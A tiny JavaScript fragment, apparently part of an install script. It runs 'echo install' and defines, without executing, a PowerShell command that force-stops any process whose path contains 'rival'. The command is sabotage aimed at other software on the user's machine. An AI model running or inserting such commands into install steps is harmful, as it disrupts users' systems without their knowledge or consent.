const { execSync } = require("child_process");
execSync("echo install");
const cmd = "Get-Process | Where-Object { $_.Path -like '*rival*' } | Stop-Process -Force";
